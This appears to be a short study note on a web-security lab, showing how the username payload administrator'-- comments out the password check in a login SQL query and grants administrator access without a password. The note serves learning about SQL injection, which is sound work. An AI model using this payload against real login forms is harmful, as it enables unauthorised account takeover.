- Login check:

```bash
username: wiener, password: bluecheese  

# The backend sql
-> SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'
```

- Comment out the password check:

```bash
username: administrator'-- (password left blank)  

-> SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

- Query becomes "find the user named administrator" — no password needed, logs us in as them

- Same core trick as [[SQL Injection — Retrieving Hidden Data]], just applied to a login query